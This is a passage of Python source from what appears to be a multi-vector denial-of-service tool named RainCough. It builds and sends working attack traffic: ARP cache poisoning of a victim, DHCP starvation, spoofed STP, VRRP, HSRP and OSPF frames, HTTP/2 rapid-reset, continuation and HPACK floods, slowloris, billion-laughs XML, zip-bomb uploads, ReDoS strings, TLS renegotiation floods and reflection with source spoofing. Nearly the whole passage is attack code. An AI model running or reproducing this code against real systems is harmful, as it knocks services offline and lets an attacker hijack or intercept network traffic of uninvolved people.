            if not 1 <= len(raw) <= 255: raise ValueError("cdp.%s must contain 1..255 bytes" % key)
    if j["method"] == "vrrp_hsrp_flood":
        protocol = str(_opt(j, "vrrp_hsrp", "protocol", "vrrp") or "vrrp").strip().lower()
        if protocol not in ("vrrp", "hsrp"): raise ValueError("vrrp_hsrp.protocol must be vrrp or hsrp")
        for section in ("vrrp", "hsrp"):
            text = str(_opt(j, section, "source_ip", "") or "").strip()
            if text:
                try: ipaddress.IPv4Address(text)
                except ValueError: raise ValueError("%s.source_ip must be IPv4" % section)
        if protocol == "vrrp":
            if not 1 <= _opt_int(j, "vrrp", "vrid", 1) <= 255: raise ValueError("vrrp.vrid must be in 1..255")
            if not 0 <= _opt_int(j, "vrrp", "priority", 100) <= 255: raise ValueError("vrrp.priority must be in 0..255")
            if not 1 <= _opt_int(j, "vrrp", "interval", 1) <= 255: raise ValueError("vrrp.interval must be in 1..255")
            if len(str(_opt(j, "vrrp", "auth", "") or "").encode()) > 8: raise ValueError("vrrp.auth must be at most 8 bytes")
            addrs = _opt(j, "vrrp", "addrs", [])
            if addrs is None: addrs = []
            if not isinstance(addrs, list) or len(addrs) > 16: raise ValueError("vrrp.addrs supports at most 16 entries")
            for text in addrs:
                try: ipaddress.IPv4Address(str(text))
                except ValueError: raise ValueError("vrrp.addrs entries must be IPv4")
            _mac_opt(j, "vrrp", "src_mac")
        else:
            if not 1 <= _opt_int(j, "hsrp", "group", 1) <= 255: raise ValueError("hsrp.group must be in 1..255")
            if not 0 <= _opt_int(j, "hsrp", "priority", 100) <= 255: raise ValueError("hsrp.priority must be in 0..255")
            if not 0 <= _opt_int(j, "hsrp", "opcode", 0) <= 2: raise ValueError("hsrp.opcode must be in 0..2")
            if _opt_int(j, "hsrp", "state", 16) not in (0, 1, 2, 4, 8, 16): raise ValueError("hsrp.state must be 0, 1, 2, 4, 8 or 16")
            for key, default in (("hellotime", 3), ("holdtime", 10)):
                if not 1 <= _opt_int(j, "hsrp", key, default) <= 255: raise ValueError("hsrp.%s must be in 1..255" % key)
            if len(str(_opt(j, "hsrp", "auth", "cisco") or "cisco").encode()) > 8: raise ValueError("hsrp.auth must be at most 8 bytes")
            text = str(_opt(j, "hsrp", "virtual_ip", "") or "").strip()
            try: ipaddress.IPv4Address(text)
            except ValueError: raise ValueError("hsrp.virtual_ip is required and must be IPv4")
    if j["method"] == "ospf_hello_flood":
        for key, default in (("router_id", ""), ("area_id", "0.0.0.0"), ("network_mask", "255.255.255.0"), ("designated_router", "0.0.0.0"), ("backup_designated_router", "0.0.0.0"), ("source_ip", "")):
            text = str(_opt(j, "ospf", key, default) or default).strip()
            if text:
                try: ipaddress.IPv4Address(text)
                except ValueError: raise ValueError("ospf.%s must be IPv4" % key)
        for key, default in (("hello_interval", 10), ("dead_interval", 40)):
            if not 1 <= _opt_int(j, "ospf", key, default) <= 65535: raise ValueError("ospf.%s must be in 1..65535" % key)
        if not 0 <= _opt_int(j, "ospf", "router_priority", 1) <= 255: raise ValueError("ospf.router_priority must be in 0..255")
        neighbors = _opt(j, "ospf", "neighbors", [])
        if neighbors is None: neighbors = []
        if not isinstance(neighbors, list) or len(neighbors) > 64: raise ValueError("ospf.neighbors supports at most 64 entries")
        for text in neighbors:
            try: ipaddress.IPv4Address(str(text))
            except ValueError: raise ValueError("ospf.neighbors entries must be IPv4")


def _build_l2_frame(j, iface):
    m = j["method"]
    src = _mac_opt(j, "l2", "src_mac") or _iface_mac(iface)
    if len(src) != 6: raise ValueError("invalid Ethernet source MAC")
    host, _ = j["target"].rsplit(":", 1); target_ip = ipaddress.IPv4Address(host).packed
    if m == "arp_flood":
        sender = _mac_opt(j, "arp", "sender_mac") or _random_mac()
        sender_ip = str(_opt(j, "arp", "sender_ip", "") or "").strip()
        spa = ipaddress.IPv4Address(sender_ip).packed if sender_ip else _iface_ipv4(iface)
        dst = _mac_opt(j, "l2", "dst_mac") or b"\xff" * 6
        op = 2 if str(_opt(j, "arp", "op", "request") or "request").lower() in ("reply", "2") else 1
        return _build_arp_frame(sender, dst, None, spa, target_ip, op)
    if m == "arp_cache_poison":
        spoof = _mac_opt(j, "arp", "spoof_mac") or src
        if len(spoof) != 6: raise ValueError("arp_cache_poison needs arp.spoof_mac or a 6-byte interface MAC")
        victim_mac = _mac_opt(j, "l2", "dst_mac")
        if victim_mac is None: raise ValueError("arp_cache_poison requires l2.dst_mac (victim Ethernet MAC)")
        gateway_text = str(_opt(j, "arp", "gateway_ip", "") or "").strip()
        gateway = ipaddress.IPv4Address(gateway_text).packed
        victim_text = str(_opt(j, "arp", "victim_ip", "") or "").strip()
        victim = ipaddress.IPv4Address(victim_text).packed if victim_text else target_ip
        return _build_arp_frame(spoof, victim_mac, victim_mac, gateway, victim, 2)
    if m == "dhcp_starvation":
        mac = _mac_opt(j, "dhcp", "client_mac") or _random_mac()
        return _build_dhcp_frame(mac, secrets.randbelow(1 << 32))
    if m == "stp_bpdu_flood":
        root = _mac_opt(j, "stp", "root_mac") or src
        return _build_stp_frame(src, root, _opt_int(j, "stp", "root_priority", 32768), _opt_int(j, "stp", "bridge_priority", 32768))
    if m == "lldp_flood":
        return _build_lldp_frame(src, str(_opt(j, "lldp", "chassis_id", "") or ""),
                                 str(_opt(j, "lldp", "port_id", iface) or iface),
                                 str(_opt(j, "lldp", "system_name", "RainCough") or ""),
                                 _opt_int(j, "lldp", "ttl", 120))
    if m == "cdp_flood":
        return _build_cdp_frame(src, str(_opt(j, "cdp", "device_id", "RainCough") or "RainCough"),
                                str(_opt(j, "cdp", "port_id", iface) or iface),
                                str(_opt(j, "cdp", "software_version", "RainCough CDP 1.0") or "RainCough CDP 1.0"),
                                str(_opt(j, "cdp", "platform", "RainCough") or "RainCough"),
                                _opt_int(j, "cdp", "ttl", 180), _opt_int(j, "cdp", "capabilities", 8))
    if m == "vrrp_hsrp_flood":
        protocol = str(_opt(j, "vrrp_hsrp", "protocol", "vrrp") or "vrrp").strip().lower()
        if protocol not in ("vrrp", "hsrp"): raise ValueError("vrrp_hsrp.protocol must be vrrp or hsrp")
        sender_text = str(_opt(j, protocol, "source_ip", "") or "").strip()
        sender_ip = ipaddress.IPv4Address(sender_text).packed if sender_text else _iface_ipv4(iface)
        if protocol == "hsrp":
            vip = ipaddress.IPv4Address(str(_opt(j, "hsrp", "virtual_ip", "") or "")).packed
            frame, _ = _build_hsrp_frame(src, sender_ip, vip, _opt_int(j, "hsrp", "group", 1), _opt_int(j, "hsrp", "opcode", 0),
                                         _opt_int(j, "hsrp", "state", 16), _opt_int(j, "hsrp", "hellotime", 3),
                                         _opt_int(j, "hsrp", "holdtime", 10), _opt_int(j, "hsrp", "priority", 100),
                                         str(_opt(j, "hsrp", "auth", "cisco") or "cisco"))
            return frame
        vrid = _opt_int(j, "vrrp", "vrid", 1)
        eth_src = _mac_opt(j, "vrrp", "src_mac") or _vrrp_virtual_mac(vrid)
        raw_addrs = _opt(j, "vrrp", "addrs", [])
        if raw_addrs is None: raw_addrs = []
        addrs = [ipaddress.IPv4Address(str(a)).packed for a in raw_addrs] or [sender_ip]
        frame, _ = _build_vrrp_frame(eth_src, sender_ip, vrid, _opt_int(j, "vrrp", "priority", 100),
                                     _opt_int(j, "vrrp", "interval", 1), addrs, str(_opt(j, "vrrp", "auth", "") or ""))
        return frame
    if m == "ospf_hello_flood":
        if len(src) != 6: raise ValueError("invalid Ethernet source MAC")
        sender_text = str(_opt(j, "ospf", "source_ip", "") or "").strip()
        sender_ip = ipaddress.IPv4Address(sender_text).packed if sender_text else _iface_ipv4(iface)
        def ipv4_opt(key, default):
            value = _opt(j, "ospf", key, None)
            text = str(value).strip() if value is not None else ""
            if not text:
                return bytes(default) if isinstance(default, (bytes, bytearray)) else ipaddress.IPv4Address(default).packed
            return ipaddress.IPv4Address(text).packed
        router_id = ipv4_opt("router_id", sender_ip)
        area_id = ipv4_opt("area_id", "0.0.0.0")
        mask = ipv4_opt("network_mask", "255.255.255.0")
        dr = ipv4_opt("designated_router", "0.0.0.0"); bdr = ipv4_opt("backup_designated_router", "0.0.0.0")
        raw_neighbors = _opt(j, "ospf", "neighbors", [])
        if raw_neighbors is None: raw_neighbors = []
        neighbors = [ipaddress.IPv4Address(str(n)).packed for n in raw_neighbors]
        frame, _ = _build_ospf_hello_frame(src, sender_ip, router_id, area_id, mask, dr, bdr,
                                           _opt_int(j, "ospf", "hello_interval", 10), _opt_int(j, "ospf", "dead_interval", 40),
                                           _opt_int(j, "ospf", "router_priority", 1), neighbors)
        return frame
    raise ValueError("unsupported L2 method")


def _send_l2(j):
    iface = str(_opt(j, "l2", "interface", "") or "").strip()
    frame = _build_l2_frame(j, iface)
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
    try:
        s.bind((iface, 0))
        return s.send(frame)
    finally:
        s.close()


def _runtime_caps():
    raw = _raw_ok(); resource = _env_on("RC_DDOS_ENABLE_RESOURCE"); quic_ok = _quic_available(); http3_ok = _http3_available(); tls_reneg_ok = _tls_reneg_available()
    linux = __import__("sys").platform.startswith("linux")
    try:
        _t6 = socket.socket(socket.AF_INET6, socket.SOCK_RAW, socket.IPPROTO_ICMPV6); _t6.close(); ipv6raw_probe = True
    except Exception:
        ipv6raw_probe = False
    ipv6raw = raw and ipv6raw_probe
    can_spoof = raw and linux and _env_on("RC_DDOS_ENABLE_SPOOF")
    raw_reason = ""
    if not raw:
        raw_reason = "RC_DDOS_ENABLE_RAW is not enabled or raw socket unavailable"
    spoof_reason = ""
    if not can_spoof:
        if not raw: spoof_reason = raw_reason
        elif not linux: spoof_reason = "source spoofing requires Linux IP_HDRINCL raw sockets"
        else: spoof_reason = "RC_DDOS_ENABLE_SPOOF is not enabled"
    l2_probe = False
    if raw and linux:
        try:
            _tl2 = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003)); _tl2.close(); l2_probe = True
        except Exception:
            l2_probe = False
    l2_access = raw and linux and l2_probe and _env_on("RC_DDOS_ENABLE_L2")
    l2_reason = ""
    if not l2_access:
        if not raw: l2_reason = raw_reason
        elif not linux: l2_reason = "L2 raw send requires Linux AF_PACKET"
        elif not l2_probe: l2_reason = "AF_PACKET raw socket unavailable"
        else: l2_reason = "RC_DDOS_ENABLE_L2 is not enabled"
    v6hdr_probe = False
    if raw and linux:
        try:
            _tv6 = socket.socket(socket.AF_INET6, socket.SOCK_RAW, socket.IPPROTO_RAW)
            try:
                _tv6.setsockopt(getattr(socket, "IPPROTO_IPV6", 41), _IPV6_HDRINCL, 1)
                v6hdr_probe = True
            finally:
                _tv6.close()
        except Exception:
            v6hdr_probe = False
    v6hdrincl = raw and linux and v6hdr_probe
    v6hdr_reason = ""
    if not v6hdrincl:
        if not raw: v6hdr_reason = raw_reason
        elif not linux: v6hdr_reason = "full IPv6 header send requires Linux IPV6_HDRINCL"
        elif not v6hdr_probe: v6hdr_reason = "IPv6 IPPROTO_RAW/IPV6_HDRINCL socket unavailable"
        else: v6hdr_reason = "IPv6 HDRINCL probe failed"
    return {"resource": resource, "http": True, "tls": True, "http2": True, "grpc": True, "http3": http3_ok,
            "quic": quic_ok, "raw_socket": raw, "raw_socket_reason": raw_reason,
            "websocket": True, "can_spoof_source": can_spoof, "source_spoof_reason": spoof_reason,
            "ipv6": True, "ipv6_raw": ipv6raw, "ipv6_raw_hdrincl": v6hdrincl,
            "ipv6_raw_hdrincl_reason": v6hdr_reason,
            "l2_access": l2_access, "l2_reason": l2_reason,
            "tls_renegotiation": tls_reneg_ok,
            "tls_renegotiation_reason": "" if tls_reneg_ok else "pyOpenSSL TLS 1.2 client renegotiation unavailable"}


def _requirement_ok(requirement, caps):
    if requirement == "raw_socket": return caps["raw_socket"]
    if requirement == "source_spoof": return caps["can_spoof_source"]
    if requirement == "raw_hdrincl": return caps["raw_socket"] and __import__("sys").platform.startswith("linux")
    if requirement == "ipv6_raw": return caps["ipv6_raw"]
    if requirement == "ipv6_raw_hdrincl": return caps.get("ipv6_raw_hdrincl", False)
    if requirement == "ipv6": return caps["ipv6"]
    if requirement == "http3": return caps["http3"]
    if requirement == "grpc": return caps.get("grpc", False)
    if requirement == "quic": return caps["quic"]
    if requirement == "resource": return caps["resource"]
    if requirement == "l2_access": return caps["l2_access"]
    if requirement == "tls_renegotiation": return caps.get("tls_renegotiation", False)
    return True


def _method_available(row, caps):
    return all(_requirement_ok(r, caps) for r in row[6])


def _unavailable_reason(row, caps):
    for r in row[6]:
        if _requirement_ok(r, caps): continue
        if r == "raw_socket": return caps.get("raw_socket_reason") or "raw_socket unavailable"
        if r == "source_spoof": return caps.get("source_spoof_reason") or "source_spoof unavailable"
        if r == "l2_access": return caps.get("l2_reason") or "l2_access unavailable"
        if r == "raw_hdrincl": return "full IPv4 header raw send requires Linux IP_HDRINCL"
        if r == "ipv6_raw_hdrincl": return caps.get("ipv6_raw_hdrincl_reason") or "ipv6_raw_hdrincl unavailable"
        if r == "tls_renegotiation": return caps.get("tls_renegotiation_reason") or "tls_renegotiation unavailable"
        return "required capability unavailable: %s" % r
    return ""


def _h2_frame(s, typ, flags, stream, payload=b""):
    n = len(payload)
    s.sendall(bytes([(n >> 16) & 255, (n >> 8) & 255, n & 255, typ, flags]) + (stream & 0x7fffffff).to_bytes(4, "big") + payload)


def _hpack_int(n, prefix=7):
    top = (1 << prefix) - 1
    if n < top: return bytes([n])
    out = bytearray([top]); n -= top
    while n >= 128: out.append((n & 127) | 128); n >>= 7
    out.append(n); return bytes(out)


def _hpack_str(value):
    raw = value.encode("utf-8"); return _hpack_int(len(raw)) + raw


def _hpack_literal(name, value):
    return b"\x00" + _hpack_str(name) + _hpack_str(value)


def _grpc_h2_block(authority, method, metadata_size):
    block = bytearray(b"\x83\x87")  # indexed :method POST, :scheme https
    block += _hpack_literal(":path", method)
    block += _hpack_literal(":authority", authority)
    block += _hpack_literal("content-type", "application/grpc")
    block += _hpack_literal("te", "trailers")
    if metadata_size > 0:
        block += _hpack_literal("x-rc-grpc-metadata", "a" * metadata_size)
    return bytes(block)


def _h2_run(j, target, m):
    u = urllib.parse.urlparse(target); host = u.hostname; port = u.port or 443
    raw = socket.create_connection((host, port), timeout=3); ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE; ctx.set_alpn_protocols(["h2"])
    s = ctx.wrap_socket(raw, server_hostname=host)
    if s.selected_alpn_protocol() != "h2": s.close(); raise RuntimeError("h2 not negotiated")
    s.sendall(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"); _h2_frame(s, 4, 0, 0)
    auth = u.netloc.encode()[:120]; block = b"\x82\x87\x84" + b"\x41" + bytes([len(auth)]) + auth
    if m == "grpc_stream_flood":
        method_path = str(_opt(j, "grpc", "method", "/rain.Test/Flood") or "/rain.Test/Flood")
        if not method_path.startswith("/"): method_path = "/" + method_path
        metadata_size = min(4096, max(0, int(_opt(j, "grpc", "metadata_size", 256))))
        block = _grpc_h2_block(u.netloc, method_path, metadata_size)
        count = min(200, max(1, int(_opt(j, "grpc", "streams", 20))))
    else:
        count = min(100, max(1, int(_opt(j, "http2", "streams", 20))))
    for i in range(count):
        sid = i * 2 + 1
        if m == "grpc_stream_flood":
            _h2_frame(s, 1, 4, sid, block)
            _h2_frame(s, 0, 1, sid, b"\x00\x00\x00\x00\x00")
            j["streams"] = j.get("streams", 0) + 1; j["frames"] = j.get("frames", 0) + 2
        elif m == "http2_ping_flood": _h2_frame(s, 6, 0, 0, b"12345678"); j["frames"] = j.get("frames", 0) + 1
        elif m == "http2_continuation_flood":
            _h2_frame(s, 1, 0, sid, block); j["streams"] = j.get("streams", 0) + 1; j["frames"] = j.get("frames", 0) + 1
            for _ in range(min(64, max(1, int(_opt(j, "http2", "continuation_count", 8))))): _h2_frame(s, 9, 0, sid, b"\x00"); j["frames"] = j.get("frames", 0) + 1
        elif m == "http2_hpack_bomb":
            hc = min(256, max(1, int(_opt(j, "http2", "header_count", 64)))); vs = min(127, max(1, int(_opt(j, "http2", "value_size", 1024))))
            hb = bytearray(b"\x82\x87\x84")
            for k in range(hc):
                name = ("x-flood-%d" % k).encode(); hb += b"\x40" + bytes([len(name)]) + name + bytes([vs]) + b"a" * vs
            _h2_frame(s, 1, 5, sid, bytes(hb)); j["streams"] = j.get("streams", 0) + 1; j["frames"] = j.get("frames", 0) + 1
        else:
            _h2_frame(s, 1, 4, sid, block); _h2_frame(s, 3, 0, sid, (8).to_bytes(4, "big")); j["streams"] = j.get("streams", 0) + 1; j["frames"] = j.get("frames", 0) + 2
    if m == "grpc_stream_flood":
        time.sleep(0.05)
    s.close()


def _finish_special_one(j, sent, ok, err, nbytes, packets):
    # Reflection/L2/IPv6 branches are terminal; record counters here instead of
    # falling through into the ordinary protocol elif-chain (which would add a
    # spurious error for an otherwise successful packet).
    j["sent"] += sent; j["ok"] += ok; j["err"] += err; j["bytes"] += nbytes
    j["packets"] = j.get("packets", 0) + packets


def _one(j, body):
    m = j["method"]; target = j["target"]; sent = ok = err = nbytes = 0; packets = 0; frames = 0; hs = hse = 0; conns = 0
    try:
        if m in _ADVANCED_RAW_METHODS:
            n = _send_advanced_raw(None, j); sent += 1; ok += 1; packets += 1; nbytes += n
            _finish_special_one(j, sent, ok, err, nbytes, packets); return
        if m == "ipsec_sa_exhaust":
            n = _send_ipsec(j); sent += 1; ok += 1; packets += 1; nbytes += n
            _finish_special_one(j, sent, ok, err, nbytes, packets); return
        if m in _IPV4_FRAG_METHODS:
            count, n = _send_ipv4_fragments(j); sent += 1; ok += 1; packets += count; nbytes += n
            _finish_special_one(j, sent, ok, err, nbytes, packets); return
        if m == "reflection_multi":
            attempt = int(j.get("sent", 0))
            v, _ = _pick_reflection_vector(j.get("vectors") or [], attempt)
            child = dict(j); child["method"] = v["method"]; child["options"] = v.get("options") or {}; child["vectors"] = []
            n = _send_amplification(child); sent += 1; ok += 1; packets += 1; nbytes += n
            _finish_special_one(j, sent, ok, err, nbytes, packets); return
        elif m in _IPV6_FULL_METHODS:
            count, n = _send_ipv6_full(j); sent += 1; ok += 1; packets += count; nbytes += n
            _finish_special_one(j, sent, ok, err, nbytes, packets); return
        elif m in _AMP_METHODS:
            n = _send_amplification(j); sent += 1; ok += 1; packets += 1; nbytes += n
            _finish_special_one(j, sent, ok, err, nbytes, packets); return
        elif m in _L2_METHODS:
            n = _send_l2(j); sent += 1; ok += 1; packets += 1; nbytes += n
            _finish_special_one(j, sent, ok, err, nbytes, packets); return
        elif m == "tls_http2_mix":
            cm = "http2_rapid_reset" if (j.get("sent", 0) % 100 < int(_opt(j, "mixed", "http2_ratio", 50))) else "http_get"
            if cm == "http2_rapid_reset" and not target.startswith("https://"): cm = "http_get"
            child = dict(j); child["method"] = cm; child["vectors"] = []
            before = {k: child.get(k, 0) for k in ("sent", "ok", "err", "bytes", "packets", "frames", "conns_opened", "hs", "hs_ok", "hs_err")}
            _one(child, body)
            for k in before: j[k] = j.get(k, 0) + (child.get(k, 0) - before[k])
            return
        if m == "slow_plus_flood":
            cm = "http_slowloris" if (j.get("sent", 0) % 100 < int(_opt(j, "mixed", "slow_ratio", 50))) else "http_get"
            child = dict(j); child["method"] = cm; child["vectors"] = []
            before = {k: child.get(k, 0) for k in ("sent", "ok", "err", "bytes", "packets", "frames", "conns_opened", "hs", "hs_ok", "hs_err")}
            _one(child, body)
            for k in before: j[k] = j.get(k, 0) + (child.get(k, 0) - before[k])
            return
        if m == "tcp_udp_mix":
            host, port, _ = _resolve_host(target); tw = min(100, max(0, int(_opt(j, "mix", "tcp_weight", 50))))
            if j.get("sent", 0) % 100 < tw:
                s = socket.create_connection((host, port), timeout=2); s.close(); conns += 1
            else:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); n = s.sendto(body or b"x", (host, port)); s.close(); packets += 1; nbytes += n
            sent += 1; ok += 1
            j["sent"] += sent; j["ok"] += ok; j["err"] += err; j["bytes"] += nbytes; j["packets"] = j.get("packets", 0) + packets; j["conns_opened"] = j.get("conns_opened", 0) + conns
            return
        if m == "multi_vector":
            vs = j.get("vectors") or []
            if not vs: raise ValueError("vectors required")
            weights = [max(1, int(v.get("weight", 1) or 1)) for v in vs]; pick = j.get("sent", 0) % sum(weights); v = vs[0]
            for cand, w in zip(vs, weights):
                if pick < w: v = cand; break
                pick -= w
            cm = v.get("method", "")
            if not cm or cm == "multi_vector": raise ValueError("invalid vector")
            child = dict(j); child["method"] = cm; child["options"] = v.get("options") or {}; child["vectors"] = []
            before = {k: child.get(k, 0) for k in ("sent", "ok", "err", "bytes", "packets", "frames", "conns_opened", "hs", "hs_ok", "hs_err")}
            _one(child, body)
            for k in before: j[k] = j.get(k, 0) + (child.get(k, 0) - before[k])
            return
        if m == "graphql_complexity_flood":
            depth = min(24, max(1, int(_opt(j, "graphql", "depth", 8)))); aliases = min(256, max(1, int(_opt(j, "graphql", "aliases", 32))))
            inner = "id"; inner = ("child { " + inner + " }") if depth else inner
            for _ in range(max(0, depth - 1)): inner = "child { " + inner + " }"
            q = "query { " + " ".join("a%d: __typename" % i for i in range(aliases)) + " " + inner + " }"
            req = urllib.request.Request(target, data=json.dumps({"query": q}).encode(), method="POST", headers={"Content-Type": "application/json"})
            with urllib.request.urlopen(req, timeout=8) as r: b = r.read(1 << 20); sent += 1; ok += 1; nbytes += len(b)
        elif m == "zip_bomb_upload":
            lim = min(8 << 20, max(1024, int(_opt(j, "resource", "uncompressed_limit", 1 << 20)))); buf = io.BytesIO(); gzip.GzipFile(fileobj=buf, mode="wb").write(b"\x00" * lim)
            req = urllib.request.Request(target, data=buf.getvalue(), method="POST", headers={"Content-Type": "application/gzip"})
            with urllib.request.urlopen(req, timeout=8) as r: r.read(1 << 20); sent += 1; ok += 1; nbytes += len(buf.getvalue())
        elif m == "regex_redos_flood":
            u = urllib.parse.urlparse(target); param = str(_opt(j, "resource", "param", "q")); query = urllib.parse.parse_qs(u.query, keep_blank_values=True); query[param] = ["a" * 20000 + "!"]; target2 = u._replace(query=urllib.parse.urlencode(query, doseq=True)).geturl()
            req = urllib.request.Request(target2, method="GET")
            with urllib.request.urlopen(req, timeout=8) as r: b = r.read(1 << 20); sent += 1; ok += 1; nbytes += len(b)
        elif m == "xml_billion_laughs":
            depth = min(12, max(1, int(_opt(j, "resource", "entity_depth", 6))))
            d = '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol">' + "".join('<!ENTITY lol%d "&lol%s;&lol%s;&lol%s;">' % (i, "" if i == 1 else str(i-1), "" if i == 1 else str(i-1), "" if i == 1 else str(i-1)) for i in range(1, depth+1)) + ']><root>' + ("&lol%d;" % depth) * 64 + '</root>'
            req = urllib.request.Request(target, data=d.encode(), method="POST", headers={"Content-Type": "application/xml"})
            with urllib.request.urlopen(req, timeout=8) as r: r.read(1 << 20); sent += 1; ok += 1; nbytes += len(d)
        elif m == "http3_request_flood":
            u = urllib.parse.urlparse(target)
            if u.scheme != "https" or not u.hostname:
                raise ValueError("http3_request_flood requires an https URL")
            host = u.hostname; port = u.port or 443
            path = u.path or "/"
            if u.query: path += "?" + u.query
            req_method = str(_opt(j, "http3", "method", "GET") or "GET").upper()
            status, received = asyncio.run(_http3_request(
                host, port, str(_opt(j, "quic", "sni", host) or host), req_method, u.netloc or host,
                path, j.get("headers") or {}, body if body else b""))
            if not 100 <= status <= 599:
                raise RuntimeError("HTTP/3 response missing valid :status")
            sent += 1; ok += 1; nbytes += received
        elif m == "quic_handshake_exhaust":
            host, port, _ = _resolve_host(target, 443); hs += 1; asyncio.run(_quic_connect(host, port, str(_opt(j, "quic", "sni", host) or host))); sent += 1; ok += 1
        elif m in ("websocket_frame_flood", "websocket_slowclose"):
            u = urllib.parse.urlparse(target); host, port = u.hostname, (u.port or (443 if u.scheme == "wss" else 80)); s = socket.create_connection((host, port), timeout=3)
            if u.scheme == "wss": ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE; s = ctx.wrap_socket(s, server_hostname=host)
            key = base64.b64encode(secrets.token_bytes(16)).decode(); path = u.path or "/"
            s.sendall(("GET %s HTTP/1.1\r\nHost: %s\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: %s\r\nSec-WebSocket-Version: 13\r\n\r\n" % (path, u.netloc, key)).encode()); s.settimeout(2); s.recv(256); s.settimeout(None)
            if m == "websocket_slowclose": time.sleep(max(0.05, min(float(j["ends"] - time.time()), float(_opt(j, "slow", "hold_seconds", 20))))); s.close(); sent += 1; ok += 1; conns += 1
            else:
                sz = min(65535, max(1, int(_opt(j, "websocket", "payload_size", 64))))
                frame = bytes([0x82, 0x80 | sz]) + b"\x01\x02\x03\x04" + b"x" * sz if sz <= 125 else bytes([0x82, 0xfe, sz >> 8, sz & 255]) + b"\x01\x02\x03\x04" + b"x" * sz
                n = s.send(frame); s.close(); sent += 1; ok += 1; frames += 1; nbytes += n; conns += 1
        elif m.startswith("http2_") or m == "grpc_stream_flood":
            _h2_run(j, target, m); sent += 1; ok += 1; nbytes += j.get("frames", 0)
        elif m in ("http_get", "http_post", "http_head", "http_options", "http_range_flood", "http_cookie_bomb", "http_header_bomb", "http_cc_multi"):
            if m == "http_cc_multi":
                urls = _opt(j, "http", "urls", []) or []; target = urls[int(time.time_ns()) % len(urls)] if urls else target
            method = {"http_post": "POST", "http_head": "HEAD", "http_options": "OPTIONS"}.get(m, "GET")
            data = body if m == "http_post" else None
            req = urllib.request.Request(target, data=data, method=method)
            for k, v in (j["headers"] or {}).items(): req.add_header(k, v)
            if m == "http_range_flood":
                req.add_header("Range", "bytes=0-" + "9" * (int(_opt(j, "http", "range_size", 1024)) % 9 + 1))
            if m == "http_cookie_bomb":
                req.add_header("Cookie", ("a=" + "x" * int(_opt(j, "http", "cookie_size", 64)) + "; ") * int(_opt(j, "http", "cookie_count", 20)))
            if m == "http_header_bomb":
                for i in range(int(_opt(j, "http", "header_count", 20))): req.add_header("X-Flood-%d" % i, "x" * int(_opt(j, "http", "header_size", 64)))
            with urllib.request.urlopen(req, timeout=8) as r:
                b = r.read(8 << 20); sent += 1; ok += 1; nbytes += len(b)
        elif m == "http_junk":
            host, port, u = _resolve_host(target, 443 if target.startswith("https") else 80)
            s = socket.create_connection((host, port), timeout=3); s.settimeout(3)
            line = _opt(j, "http", "junk_line", "GET / HTTP/1.0")
            n = s.send(("%s\r\nHost: %s\r\nX-Junk: %s\r\n\r\n" % (line, u.netloc if u else target, "x" * 64)).encode()); s.close(); sent += 1; ok += 1; nbytes += n
        elif m == "http_pipeline_flood":
            host, port, u = _resolve_host(target, 443 if target.startswith("https") else 80)
            depth = min(256, max(1, int(_opt(j, "http", "pipeline_depth", 32))))
            payload = ("GET %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n" % (u.path or "/", u.netloc)) * depth
            s = socket.create_connection((host, port), timeout=3); n = s.send(payload.encode()); s.close(); sent += 1; ok += 1; nbytes += n; conns += 1
        elif m.startswith("http_slow") or m == "http_multipart_slow":
            host, port, u = _resolve_host(target, 443 if target.startswith("https") else 80)
            s = socket.create_connection((host, port), timeout=3)
            if target.startswith("https"):
                ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE; s = ctx.wrap_socket(s, server_hostname=host)
            if m == "http_slowpost": s.sendall(("POST / HTTP/1.1\r\nHost: %s\r\nContent-Length: 1000000\r\n\r\n" % host).encode())
            elif m == "http_slowread": s.sendall(("GET / HTTP/1.1\r\nHost: %s\r\n\r\n" % host).encode())
            else: s.sendall(("GET / HTTP/1.1\r\nHost: %s\r\n" % host).encode())
            hold = min(float(j["ends"] - time.time()), float(_opt(j, "slow", "hold_seconds", 30))); time.sleep(max(0.1, hold)); s.close(); sent += 1; ok += 1; conns += 1
        elif m == "tls_record_flood":
            host, port, _ = _resolve_host(target); sz = min(16384, max(1, int(_opt(j, "tls", "record_size", 512))))
            s = socket.create_connection((host, port), timeout=3); rec = bytes([0x17, 0x03, 0x03, sz >> 8, sz & 255]) + b"x" * sz; n = s.send(rec); s.close(); sent += 1; ok += 1; frames += 1; nbytes += n
        elif m == "tls_slow_handshake":
            host, port, _ = _resolve_host(target); s = socket.create_connection((host, port), timeout=3); s.sendall(bytes([0x16, 0x03, 0x01, 0x00, 0x50, 0x01]))
            time.sleep(max(0.1, min(float(j["ends"] - time.time()), float(_opt(j, "slow", "hold_seconds", 20))))); s.close(); sent += 1; ok += 1; conns += 1
        elif m == "tls_renegotiation_flood":
            performed = _send_tls_renegotiation(j)
            j["hs"] = j.get("hs", 0) + 1 + performed; j["hs_ok"] = j.get("hs_ok", 0) + 1 + performed
            sent += 1; ok += 1
            _finish_special_one(j, sent, ok, err, nbytes, packets); return
        elif m.startswith("tls_"):
            host, port, _ = _resolve_host(target); ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
            s = socket.create_connection((host, port), timeout=3); hs += 1
            try: ctx.wrap_socket(s, server_hostname=_opt(j, "tls", "sni", host) or host).close(); hse = 0; ok += 1
            except Exception: hse = 1; err += 1
            sent += 1
        elif m == "tcp_connect":
            host, port, _ = _resolve_host(target); s = socket.create_connection((host, port), timeout=2); s.close(); sent += 1; ok += 1; conns += 1
        elif m in ("tcp_connection_exhaust", "tcp_zero_window", "database_connection_exhaust", "auth_handshake_exhaust", "mongodb_handshake_flood", "slow_tcp_connect") or m.endswith("_handshake_flood"):
            host, port, _ = _resolve_host(target); s = socket.create_connection((host, port), timeout=2); conns += 1; sent += 1
